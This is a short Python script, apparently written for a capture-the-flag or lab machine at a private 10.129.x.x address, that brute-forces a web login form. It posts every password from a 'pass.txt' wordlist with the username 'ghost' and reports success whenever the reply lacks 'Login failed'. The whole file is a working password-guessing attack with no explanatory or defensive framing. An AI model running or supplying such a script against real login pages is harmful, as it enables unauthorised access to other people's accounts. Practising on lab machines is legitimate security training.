import requests

green="\033[1;32m"
end="\033[0m"
session=requests.Session()
passlist="pass.txt"
url="http://10.129.177.212:8080/login.html?-1.-loginForm"
username="ghost"

def brutef():
	with open(passlist,"r")as f:
		for passw in f:
			passwd = passw.strip()
			if passwd :
				data ={
					'username' : username,
					'password' : passwd
				}
				print(f"\n try {username} : {passwd}") 
				reponse=session.post(url,data=data)
				
				if "Login failed" not in reponse.text:
					print(f"\n\n {green} PassTrouve {username} : {passwd} {end}")
					exit()	
	
brutef()
